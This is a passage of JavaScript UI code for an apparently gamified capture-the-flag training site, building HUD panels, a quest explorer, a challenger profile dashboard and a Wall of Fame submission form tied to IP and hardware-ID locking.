        vBezelFullBtn.textContent = '⛶ FULL MODE';
        topVDisplayBtn.classList.remove('is-active');
        if (activeDeckTab === 'vdisplay') {
          activeDeckTab = 'shell';
          renderDeckTabs();
          renderCompanionBody();
        }
        playDeckSfx('close');
        return;
      }
      vDisplayVisible = true;
      topVDisplayBtn.classList.add('is-active');
      startDeckCanvasLoop();
      const nowD = new Date();
      syncVDisplayTray(`${String(nowD.getHours()).padStart(2, '0')}:${String(nowD.getMinutes()).padStart(2, '0')}:${String(nowD.getSeconds()).padStart(2, '0')}`, nowD);
      if (typeof hydrateVisitorIpTelemetry === 'function') hydrateVisitorIpTelemetry();
      const isVisitorOnly = !isVAdmin();
      const autoMobileFull = Boolean(forceFull) || isVisitorOnly || isCompactViewport();
      if (!isVisitorOnly) {
        if (!companionVisible) setCompanionOpen(true, 'vdisplay');
        else {
          activeDeckTab = 'vdisplay';
          renderDeckTabs();
          renderCompanionBody();
        }
      }
      if (autoMobileFull) setVDisplayFullscreen(true);
      requestAnimationFrame(() => applyVDisplayConfigToDom());
      playVirtualOsBoot(Boolean(forceBoot), () => {
        if (!isVisitorOnly && !isCompactViewport() && !vOpenWindows.size) ensureDefaultVirtualWindows();
        applyVDisplayConfigToDom();
        saveVDisplaySessionState(true);
      });
    }

    // ==================== 6-PANEL MULTI-HUD ANIMATED CTF LABYRINTH STAGE (DESKTOP LEFT + MOBILE DRAWER) ====================
    let ctfHudTimers = [];
    let ctfRadarInterval = null;
    let ctfDossierInterval = null;
    let ctfRadarTickIdx = 0;
    let ctfDossierIdx = 0;

    const ctfSealPills = [
      SEC.el('span', { className: 'cmd-ctf-seal-pill is-current', text: 'EASY 0/25' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'NORM 0/30' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'HARD 0/25' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'ELITE 0/20' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'RANK 0/9' })
    ];

    const ctfTty1Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty2Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty3Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty4Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty5Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty6Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });

    // Live Visitor Telemetry State for Upper Multi-HUD Ribbon (100% public client/visitor info)
    const ctfVisitorNet = {
      ip: 'RESOLVING...',
      loc: 'Detecting Region...',
      isp: 'Checking Network...',
      fetched: false
    };
    function getVisitorDeviceLabel() {
      const ua = String(navigator.userAgent || '');
      const os = /Windows/i.test(ua) ? 'Windows'
        : /Android/i.test(ua) ? 'Android'
        : /iPhone|iPad|iOS/i.test(ua) ? 'iOS'
        : /Mac OS X/i.test(ua) ? 'macOS'
        : /Linux/i.test(ua) ? 'Linux' : 'OS';
      const br = /Edg\//i.test(ua) ? 'Edge'
        : /Firefox\//i.test(ua) ? 'Firefox'
        : /Chrome\//i.test(ua) ? 'Chrome'
        : /Safari\//i.test(ua) ? 'Safari' : 'Browser';
      return `${os} • ${br} • ${global.innerWidth}×${global.innerHeight}`;
    }

    const ctfStatPointsVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v cmd-ctf-stat-cell__v--ok', text: `0 / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP` });
    const ctfStatPointsSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: `SOLVED: 0/${CTF_QUEST_CHAIN.length} CHALLENGES` });
    const ctfStatXpFill = SEC.el('div', { className: 'cmd-ctf-xp-fill' });

    const ctfStatPhaseVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v cmd-ctf-stat-cell__v--warn', text: 'PHASE 1 // EASY TIER' });
    const ctfStatPhaseSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: 'RANK 0 // SECURITY TRAINEE' });

    const ctfStatActiveVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v', text: 'CTF-001 [EASY] +100XP' });
    const ctfStatActiveSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: 'Click to inspect active quest in TTY0' });

    const ctfStatIpVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v', text: 'IP: RESOLVING...' });
    const ctfStatIpSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: getVisitorDeviceLabel() });

    const ctfDockToggleBtns = [];
    const ctfMiniTerms = [];
    const ctfPanelDefs = [
      { slot: 1, key: 'TTY1', title: 'TTY1 // CTF LADDER', tag: 'R0 → R9', tagCls: 'cmd-ctf-mini-term__tag--ok', body: ctfTty1Body, sweep: false },
      { slot: 2, key: 'TTY2', title: 'TTY2 // ARENA & 21 TOOLS', tag: 'CLICK EXEC', tagCls: '', body: ctfTty2Body, sweep: false },
      { slot: 3, key: 'TTY3', title: 'TTY3 // LIVE SENSOR', tag: 'LIVE', tagCls: 'cmd-ctf-mini-term__tag--crit', body: ctfTty3Body, sweep: true },
      { slot: 4, key: 'TTY4', title: 'TTY4 // LAB EVIDENCE', tag: '14 FILES', tagCls: 'cmd-ctf-mini-term__tag--warn', body: ctfTty4Body, sweep: false },
      { slot: 5, key: 'TTY5', title: 'TTY5 // ACTIVE OPS', tag: `${CTF_TOTAL_XP_POOL.toLocaleString()} XP`, tagCls: 'cmd-ctf-mini-term__tag--ok', body: ctfTty5Body, sweep: true },
      { slot: 6, key: 'TTY6', title: 'TTY6 // WORLD & RANKS', tag: 'UNLOCK', tagCls: 'cmd-ctf-mini-term__tag--crit', body: ctfTty6Body, sweep: false }
    ];

    function syncDockButtonStates() {
      ctfMiniTerms.forEach((panel, idx) => {
        const btn = ctfDockToggleBtns[idx];
        if (!btn) return;
        const isHidden = panel.classList.contains('is-hidden-slot');
        btn.classList.toggle('is-on', !isHidden);
        btn.classList.toggle('is-off', isHidden);
        btn.setAttribute('aria-pressed', String(!isHidden));
      });
    }

    function setPanelHidden(idx, hide) {
      const panel = ctfMiniTerms[idx];
      if (!panel) return;
      if (hide) panel.classList.remove('is-popout');
      panel.classList.toggle('is-hidden-slot', hide);
      if (!hide) panel.classList.add('is-popped');
      playHudSfx('tty-key');
      syncDockButtonStates();
    }

    function togglePanelPopout(idx) {
      const panel = ctfMiniTerms[idx];
      if (!panel) return;
      const willPop = !panel.classList.contains('is-popout');
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
      if (willPop) {
        panel.classList.remove('is-collapsed', 'is-hidden-slot');
        panel.classList.add('is-popped', 'is-popout');
      }
      playHudSfx(willPop ? 'open' : 'close');
      syncDockButtonStates();
    }

    ctfPanelDefs.forEach((pdef, idx) => {
      const collapseBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn',
        text: '−',
        'aria-label': `Collapse or expand ${pdef.key}`,
        title: `Collapse / Expand ${pdef.key}`,
        onClick: () => {
          const panel = ctfMiniTerms[idx];
          if (!panel) return;
          panel.classList.remove('is-popout');
          const next = !panel.classList.contains('is-collapsed');
          panel.classList.toggle('is-collapsed', next);
          collapseBtn.textContent = next ? '+' : '−';
          playHudSfx('tty-key');
        }
      });
      const popBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn',
        text: '⤢',
        'aria-label': `Pop out or dock ${pdef.key}`,
        title: `Pop-Out / Dock ${pdef.key}`,
        onClick: () => togglePanelPopout(idx)
      });
      const hideBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn cmd-ctf-win-btn--close',
        text: '×',
        'aria-label': `Hide ${pdef.key}`,
        title: `Hide ${pdef.key} (unhide from upper dock)`,
        onClick: () => setPanelHidden(idx, true)
      });

      const children = [
        SEC.el('div', { className: 'cmd-ctf-mini-term__bar' }, [
          SEC.el('span', { className: 'cmd-ctf-mini-term__title', text: pdef.title, title: pdef.title }),
          SEC.el('div', { className: 'cmd-ctf-mini-term__right' }, [
            SEC.el('span', { className: `cmd-ctf-mini-term__tag${pdef.tagCls ? ` ${pdef.tagCls}` : ''}`, text: pdef.tag }),
            collapseBtn,
            popBtn,
            hideBtn
          ])
        ])
      ];
      if (pdef.sweep) {
        children.push(SEC.el('div', { className: 'cmd-ctf-sweep-track' }, [SEC.el('div', { className: 'cmd-ctf-sweep-fill' })]));
      }
      children.push(pdef.body);
      const panelEl = SEC.el('article', { className: 'cmd-ctf-mini-term', 'data-hud-slot': String(pdef.slot) }, children);
      panelEl._collapseBtn = collapseBtn;
      ctfMiniTerms.push(panelEl);

      const dockBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-dock-btn is-on',
        text: pdef.key,
        'aria-pressed': 'true',
        title: `Show / Hide ${pdef.key}`,
        onClick: () => setPanelHidden(idx, !ctfMiniTerms[idx].classList.contains('is-hidden-slot'))
      });
      ctfDockToggleBtns.push(dockBtn);
    });

    // Interactive Pop-Out 100-Quest Explorer Modal inside Multi-HUD Stage
    let ctfExplorerFilter = 'all';
    const ctfExplorerListEl = SEC.el('div', { className: 'cmd-ctf-explorer-list' });
    const ctfExplorerFilterBtns = [];
    function renderCtfExplorerModal() {
      ctfExplorerListEl.textContent = '';
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const active = getActiveQuest();
      const filtered = ctfExplorerFilter === 'all'
        ? CTF_QUEST_CHAIN
        : CTF_QUEST_CHAIN.filter((q) => q.tier === ctfExplorerFilter);
      filtered.forEach((q) => {
        const solved = solvedSet.has(q.id);
        const unlocked = isQuestUnlocked(q);
        const isAct = active && active.id === q.id;
        const item = SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-qitem${solved ? ' is-solved' : ''}${isAct ? ' is-active' : ''}`,
          disabled: !unlocked,
          onClick: () => {
            if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
            runFromHudChip(`hop ${q.num}`);
          }
        }, [
          SEC.el('div', { className: 'cmd-ctf-qitem__top' }, [
            SEC.el('span', { text: `${solved ? '✓' : (unlocked ? (isAct ? '►' : '○') : '🔒')} ${q.id} [${q.tierLabel}]` }),
            SEC.el('span', { text: unlocked ? `+${q.xp} XP` : `RANK ${q.reqRank}+` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-qitem__title', text: q.title }),
          SEC.el('div', { className: 'cmd-ctf-qitem__meta', text: `${q.domain} • Tool: ${q.toolHint || 'analysis'}` })
        ]);
        ctfExplorerListEl.appendChild(item);
      });
      ctfExplorerFilterBtns.forEach((b) => {
        b.classList.toggle('is-on', b.getAttribute('data-qtier') === ctfExplorerFilter);
      });
    }

    ['all', 'easy', 'normal', 'hard', 'elite'].forEach((tierKey) => {
      ctfExplorerFilterBtns.push(SEC.el('button', {
        type: 'button',
        className: `cmd-ctf-dock-btn${tierKey === 'all' ? ' is-on' : ''}`,
        'data-qtier': tierKey,
        text: tierKey === 'all' ? `ALL ${CTF_QUEST_CHAIN.length}` : tierKey.toUpperCase(),
        onClick: () => {
          ctfExplorerFilter = tierKey;
          renderCtfExplorerModal();
        }
      }));
    });

    const ctfExplorerPopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': `${CTF_QUEST_CHAIN.length}-Challenge Quest Explorer` }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: `${CTF_QUEST_CHAIN.length}-CHALLENGE CYBERSECURITY QUEST EXPLORER // CLICK ANY UNLOCKED QUEST TO HOP` }),
        SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
          ...ctfExplorerFilterBtns,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: 'CLOSE ×',
            onClick: () => ctfExplorerPopEl.classList.add('is-hidden')
          })
        ])
      ]),
      ctfExplorerListEl
    ]);

    // ==================== PERSONAL CHALLENGER PROFILE & FINISHED QUESTS DASHBOARD ====================
    let profTierFilter = 'all';
    let profDomainFilter = 'all';
    let profSortBy = 'newest';
    const ctfProfileBodyEl = SEC.el('div', { className: 'cmd-ctf-dash-body' });
    const ctfProfilePopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': 'My Challenger Profile & Finished Challenges Dashboard' }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: '👤 MY CHALLENGER PROFILE & FINISHED QUESTS DASHBOARD // TRACK SKILLS OBTAINED' }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: 'CLOSE ×',
          onClick: () => ctfProfilePopEl.classList.add('is-hidden')
        })
      ]),
      ctfProfileBodyEl
    ]);

    function renderCtfProfileModal() {
      ctfProfileBodyEl.textContent = '';
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const solvedList = CTF_QUEST_CHAIN.filter((q) => solvedSet.has(q.id));
      const curRankDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
      const xpPct = Math.min(100, Math.round((ctfQuestState.xp / Math.max(1, CTF_TOTAL_XP_POOL)) * 100));
      const ipDisplay = vAnonState.active
        ? `${vAnonState.maskedIp} [ANON SHIELD]`
        : (ctfVisitorNet.ip || 'Resolving...');
      const locDisplay = vAnonState.active
        ? `${vAnonState.city}, ${vAnonState.country}`
        : `${ctfVisitorNet.loc || 'Global Node'}${ctfVisitorNet.isp ? ` • ${ctfVisitorNet.isp}` : ''}`;

      // Editable Callsign + Live Sync to Global Ranks
      const csInput = SEC.el('input', {
        type: 'text',
        className: 'cmd-ctf-input',
        value: ctfQuestState.callsign || '',
        maxlength: '28',
        placeholder: 'Set your Operator Callsign / Handle...'
      });
      const csSaveBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-dock-btn is-on',
        text: '💾 SAVE UNIQUE NAME & SYNC',
        onClick: async () => {
          const cleanName = csInput.value.replace(/[^a-zA-Z0-9 _.-]/g, '').trim().slice(0, 28);
          if (!cleanName || cleanName.length < 2) { showToast('⚠ Enter at least 2 characters for your unique profile name.'); return; }
          const prevName = ctfQuestState.callsign;
          ctfQuestState.callsign = cleanName;
          const res = await syncCtfLeaderboardProfile();
          if (res && res.ok === false) {
            if (res.code === 'NAME_ALREADY_EXISTS') ctfQuestState.callsign = prevName;
            saveCtfQuestState();
            showToast(res.error || '⚠ Profile name or IP lock rejected this change.');
            renderCtfProfileModal();
            return;
          }
          saveCtfQuestState();
          showToast(`✅ Unique Operator Name locked & synced: ${ctfQuestState.callsign}`);
          renderCtfProfileModal();
        }
      });

      if (!isTerminalUserVerifiedForWof()) {
        ctfProfileBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
          SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: '🔒 WALL OF FAME ADMISSION SEALED — TERMINAL USER ACCESS REQUIRED' }),
          SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Unauthenticated guests are NOT added to the Public Wall of Fame or Challengers Bulletin. Crack the TerminalDeck personal user login challenge inside TTY0 (binding your own live IP endpoint or personal handle) to unlock live public ranking!' })
        ]));
      }
      if (ctfIdentityLockAlert) {
        const alertChildren = [
          SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: `🔒 1-IP • HARDWARE MACHINE ID • UNIQUE NAME RULE (${ctfIdentityLockAlert.code})` }),
          SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: ctfIdentityLockAlert.error })
        ];
        if (ctfIdentityLockAlert.boundProfile) {
          alertChildren.push(SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: `🔗 RESUME BOUND PROFILE: ${ctfIdentityLockAlert.boundProfile.callsign}`,
            onClick: () => {
              bindToExistingServerProfile(ctfIdentityLockAlert.boundProfile);
              showToast(`Resumed bound profile: ${ctfQuestState.callsign}`);
              renderCtfProfileModal();
            }
          }));
        }
        ctfProfileBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, alertChildren));
      }

      ctfProfileBodyEl.appendChild(
        SEC.el('div', { className: 'cmd-ctf-prof-grid' }, [
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'UNIQUE OPERATOR NAME (1 NAME • 1 IP • 1 HWID)' }),
            SEC.el('div', { className: 'cmd-ctf-callsign-row' }, [csInput, csSaveBtn]),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `🔒 Lock Status: ${ctfQuestState.ipLockStatus === 'VERIFIED_ISP_SWITCH' ? 'VERIFIED ISP SWITCH' : '1-IP & HARDWARE ID BOUND'} (${ctfQuestState.hwidTag || (cachedHardwareMachineId ? cachedHardwareMachineId.slice(0, 9) : 'HW-VERIFIED')})` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'YOUR REAL NODE & NETWORK INFO' }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: ipDisplay }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `${locDisplay} • ${getVisitorDeviceLabel()}` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: 'CAREER RANK & FINISHED PROGRESS' }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: curRankDef.title }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: `${solvedList.length}/${CTF_QUEST_CHAIN.length} Finished (${xpPct}%) • ${ctfQuestState.xp.toLocaleString()} / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP` })
          ])
        ])
      );

      // Skills Obtained Matrix
      const domainCounts = new Map();
      solvedList.forEach((q) => domainCounts.set(q.domain, (domainCounts.get(q.domain) || 0) + 1));
      const skillsCard = SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
        SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: `CYBERSECURITY SKILLS OBTAINED (${domainCounts.size} DOMAINS MASTERED)` })
      ]);
      if (domainCounts.size) {
        skillsCard.appendChild(
          SEC.el('div', { className: 'cmd-ctf-skill-row' }, [...domainCounts.entries()].sort((a, b) => b[1] - a[1]).map(([dom, cnt]) =>
            SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `✓ ${dom} (${cnt})` })
          ))
        );
      } else {
        skillsCard.appendChild(SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Solve your first challenge ("hop 1" or "quests") to unlock verified defensive skill badges here!' }));
      }
      ctfProfileBodyEl.appendChild(skillsCard);

      // Official Wall of Fame / Hall of Fame Profile Submission Box
      // Open to ALL Authenticated Terminal Users (synced directly to FS-VAULT Studio & Public Bulletin at ANY rank/points; unlocks "login users <your-username>" on this locked IP+HWID!)
      const isTermAuthed = isTerminalUserVerifiedForWof();
      const isWofGm = solvedList.length >= CTF_QUEST_CHAIN.length || ctfQuestState.rank >= 9;
      const wofRemaining = Math.max(0, CTF_QUEST_CHAIN.length - solvedList.length);
      const wofBox = SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
        SEC.el('div', { className: 'cmd-ctf-wof-box__head' }, [
          SEC.el('span', { text: isWofGm ? '🏆 OFFICIAL WALL OF FAME — VERIFIED 150/150 GRANDMASTER PROFILE' : '🏆 SUBMIT PROFILE TO WALL OF FAME & REGISTER YOUR IP-LOCKED USERNAME' }),
          SEC.el('span', { className: 'cmd-ctf-skill-pill', text: ctfQuestState.wallOfFameSubmitted ? '🏆 GRANDMASTER PUBLISHED' : (ctfQuestState.profileSubmitted ? '✓ PROFILE SYNCED & USERNAME BOUND' : `${solvedList.length}/${CTF_QUEST_CHAIN.length} SOLVED`) })
        ])
      ]);
      if (!isTermAuthed) {
        const wofBar = SEC.el('div', { className: 'cmd-ctf-xp-fill' });
        wofBar.style.width = `${xpPct}%`;
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-xp-track' }, [wofBar]));
        wofBox.appendChild(SEC.el('span', {
          className: 'cmd-ctf-prof-card__sub',
          text: '🔒 Crack the TerminalDeck personal IP login inside TTY0 first to unlock Hall of Fame profile submission and bind your unique IP-locked username!'
        }));
      } else {
        const wofNameIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-ctf-input',
          value: /^defender-[a-z0-9]{3,6}$/i.test(ctfQuestState.callsign || '') ? '' : (ctfQuestState.callsign || ''),
          maxlength: '28',
          placeholder: 'Unique Username / Name (becomes your IP-locked login!)'
        });
        const wofRoleIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-ctf-input',
          value: ctfQuestState.roleTitle || '',
          maxlength: '64',
          placeholder: 'Role / Specialty (e.g. SOC Analyst, DFIR Lead, White Hat)'
        });
        const wofUrlIn = SEC.el('input', {
          type: 'url',
          className: 'cmd-ctf-input cmd-ctf-wof-form__full',
          value: ctfQuestState.socialUrl || '',
          maxlength: '180',
          placeholder: 'Optional Public Profile URL (https://github.com/... or https://x.com/...)'
        });
        const wofBioIn = SEC.el('textarea', {
          className: 'cmd-ctf-wof-textarea cmd-ctf-wof-form__full',
          maxlength: '260',
          placeholder: 'Write your cybersecurity defender biography & skills obtained to inspire fellow challengers...'
        });
        wofBioIn.value = ctfQuestState.bio || '';
        const wofConsentCb = SEC.el('input', { type: 'checkbox', checked: Boolean(ctfQuestState.profileSubmitted || ctfQuestState.wallOfFameSubmitted) });
        const wofStatusEl = SEC.el('span', {
          className: 'cmd-ctf-prof-card__sub',
          text: ctfQuestState.profileSubmitted
            ? `✅ Profile synced! You can now log into TerminalDeck on this locked IP + Hardware ID using your unique username ("${ctfQuestState.callsign}"). ${isWofGm ? 'Tier 1 Grandmaster badge active!' : `${wofRemaining} quests left to earn Tier 1 Grandmaster!`}`
            : 'Submit your unique username & biography at any rank/XP to sync live to the Wall of Fame Bulletin AND enable IP-locked username login (only your IP + Hardware Machine ID can use it!).'
        });
        const wofSubmitBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
          text: ctfQuestState.profileSubmitted ? '↻ UPDATE HALL OF FAME PROFILE' : '🏆 SUBMIT TO WALL OF FAME & LOCK USERNAME',
          onClick: async () => {
            const cleanName = wofNameIn.value.replace(/[^a-zA-Z0-9 _.-]/g, '').trim().slice(0, 28);
            if (!cleanName || cleanName.length < 2 || /^defender-[a-z0-9]{3,6}$/i.test(cleanName)) {
              wofStatusEl.textContent = '⚠ Enter a unique personal username/name (at least 2 characters, not default Defender-XXXX).';
              return;
            }
            if (!wofConsentCb.checked) { wofStatusEl.textContent = '⚠ Please check the public Wall of Fame listing consent box first.'; return; }
            const cleanUrl = wofUrlIn.value.trim();
            if (cleanUrl && !/^https:\/\//i.test(cleanUrl)) { wofStatusEl.textContent = '⚠ Profile link must start with https://'; return; }
            const prevName = ctfQuestState.callsign;
            ctfQuestState.callsign = cleanName;
            ctfQuestState.roleTitle = wofRoleIn.value.trim().slice(0, 64);
            ctfQuestState.bio = wofBioIn.value.trim().slice(0, 260);
            ctfQuestState.socialUrl = cleanUrl.slice(0, 180);
            wofSubmitBtn.disabled = true;
            wofStatusEl.textContent = 'Verifying 1-IP + Hardware ID Lock, Unique Name & syncing to Wall of Fame...';
            const res = await syncCtfLeaderboardProfile({
              submitProfile: true,
              submitWallOfFame: isWofGm,
              roleTitle: ctfQuestState.roleTitle,
              bio: ctfQuestState.bio,
              socialUrl: ctfQuestState.socialUrl
            });
            wofSubmitBtn.disabled = false;
            if (res && res.ok && res.entry) {
              ctfQuestState.profileSubmitted = true;
              if (res.entry.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
              saveCtfQuestState();
              wofStatusEl.textContent = `✅ SYNCED & IP-LOCKED! "${cleanName}" is live on the Wall of Fame Bulletin and bound exclusively to your IP + Hardware Machine ID!`;
              showToast(`🏆 "${cleanName}" synced to Wall of Fame & IP-locked!`);
              playHudSfx('unlock');
              renderCtfProfileModal();
            } else if (res && res.error) {
              if (res.code === 'NAME_ALREADY_EXISTS') ctfQuestState.callsign = prevName;
              saveCtfQuestState();
              wofStatusEl.textContent = res.error;
              showToast(res.error);
            } else {
              saveCtfQuestState();
              wofStatusEl.textContent = '⚠ Could not reach live Wall of Fame API right now — try again when online.';
            }
          }
        });
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-form' }, [wofNameIn, wofRoleIn, wofUrlIn, wofBioIn]));
        wofBox.appendChild(SEC.el('label', { className: 'cmd-ctf-wof-consent' }, [
          wofConsentCb,
          SEC.el('span', { text: 'I consent to publicly publish my Unique Name/Username, Role, Biography, Rank, Finished Quests & Skills on the Wall of Fame Bulletin (my real IP is NEVER leaked publicly, and my username is strictly locked to my IP + Hardware Machine ID).' })
        ]));
        wofBox.appendChild(SEC.el('div', { className: 'cmd-ctf-dock-group' }, [wofSubmitBtn, wofStatusEl]));
      }
      ctfProfileBodyEl.appendChild(wofBox);

      // Categorize & Sort Controls for Finished Quests
      const domainsList = ['all', ...new Set(solvedList.map((q) => q.domain))];
      const domSelect = SEC.el('select', {
        className: 'cmd-ctf-select',
        'aria-label': 'Filter finished quests by skill domain',
        onChange: (e) => { profDomainFilter = e.target.value; renderCtfProfileModal(); }
      }, domainsList.map((d) => {
        const opt = SEC.el('option', { value: d, text: d === 'all' ? 'All Skill Categories' : d });
        if (d === profDomainFilter) opt.selected = true;
        return opt;
      }));
      const sortSelect = SEC.el('select', {
        className: 'cmd-ctf-select',
        'aria-label': 'Sort finished quests',
        onChange: (e) => { profSortBy = e.target.value; renderCtfProfileModal(); }
      }, [
        ['newest', 'Sort: Newest Finished'],
        ['xp', 'Sort: Highest XP'],
        ['num', 'Sort: Quest Number (#)'],
        ['domain', 'Sort: Category / Domain']
      ].map(([val, lbl]) => {
        const opt = SEC.el('option', { value: val, text: lbl });
        if (val === profSortBy) opt.selected = true;
        return opt;
      }));

      const tierRow = SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
        ...['all', 'easy', 'normal', 'hard', 'elite'].map((tk) => SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-dock-btn${profTierFilter === tk ? ' is-on' : ''}`,
          text: tk === 'all' ? `ALL FINISHED (${solvedList.length})` : tk.toUpperCase(),
          onClick: () => { profTierFilter = tk; renderCtfProfileModal(); }
        })),
        domSelect,
        sortSelect
      ]);
      ctfProfileBodyEl.appendChild(tierRow);

      let filteredSolved = solvedList.filter((q) =>
        (profTierFilter === 'all' || q.tier === profTierFilter) &&
        (profDomainFilter === 'all' || q.domain === profDomainFilter)
      );
      filteredSolved = filteredSolved.slice().sort((a, b) => {
        if (profSortBy === 'xp') return (b.xp - a.xp) || (a.num - b.num);
        if (profSortBy === 'num') return a.num - b.num;
        if (profSortBy === 'domain') return a.domain.localeCompare(b.domain) || (a.num - b.num);
        const ta = String((ctfQuestState.solvedMeta && ctfQuestState.solvedMeta[a.id] && ctfQuestState.solvedMeta[a.id].ts) || '');
        const tb = String((ctfQuestState.solvedMeta && ctfQuestState.solvedMeta[b.id] && ctfQuestState.solvedMeta[b.id].ts) || '');
        return tb.localeCompare(ta) || (b.num - a.num);
      });

      if (!filteredSolved.length) {
        ctfProfileBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: solvedList.length ? 'No finished challenges match this category filter.' : '0 Finished Challenges Yet — Start Your First Quest!' }),
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Every challenge you solve is permanently recorded here with a full explanation of what defensive cybersecurity skill you learned.' }),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
              text: '▶ JUMP TO ACTIVE QUEST NOW',
              onClick: () => { ctfProfilePopEl.classList.add('is-hidden'); runFromHudChip('quest'); }
            })
          ])
        );
      } else {
        ctfProfileBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-ctf-solved-grid' }, filteredSolved.map((q) => {
            const solvedTs = (ctfQuestState.solvedMeta && ctfQuestState.solvedMeta[q.id] && ctfQuestState.solvedMeta[q.id].ts)
              ? ctfQuestState.solvedMeta[q.id].ts.replace('T', ' ').slice(0, 16) + ' UTC'
              : 'Verified';
            return SEC.el('article', { className: 'cmd-ctf-solved-card' }, [
              SEC.el('div', { className: 'cmd-ctf-solved-card__head' }, [
                SEC.el('span', { text: `✓ ${q.id} [${q.tierLabel}]` }),
                SEC.el('span', { text: `+${q.xp} XP` })
              ]),
              SEC.el('div', { className: 'cmd-ctf-solved-card__title', text: q.title }),
              SEC.el('div', { className: 'cmd-ctf-solved-card__meta', text: `Category: ${q.domain} • Tool: ${q.toolHint || 'analysis'} • ${solvedTs}` }),
              SEC.el('div', { className: 'cmd-ctf-solved-card__lesson', text: `🎓 SKILL & LESSON OBTAINED: ${q.lesson || 'Completed real-world defensive verification task.'}` })
            ]);
          }))
        );
      }
    }

    function openCtfProfileModal() {
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      ctfExplorerPopEl.classList.add('is-hidden');
      ctfLeaderboardPopEl.classList.add('is-hidden');
      renderCtfProfileModal();
      ctfProfilePopEl.classList.remove('is-hidden');
    }

    // ==================== PUBLIC LIVE CHALLENGERS GLOBAL RANKS & WALL OF FAME BULLETIN ====================
    const ctfLbBodyEl = SEC.el('div', { className: 'cmd-ctf-dash-body' });
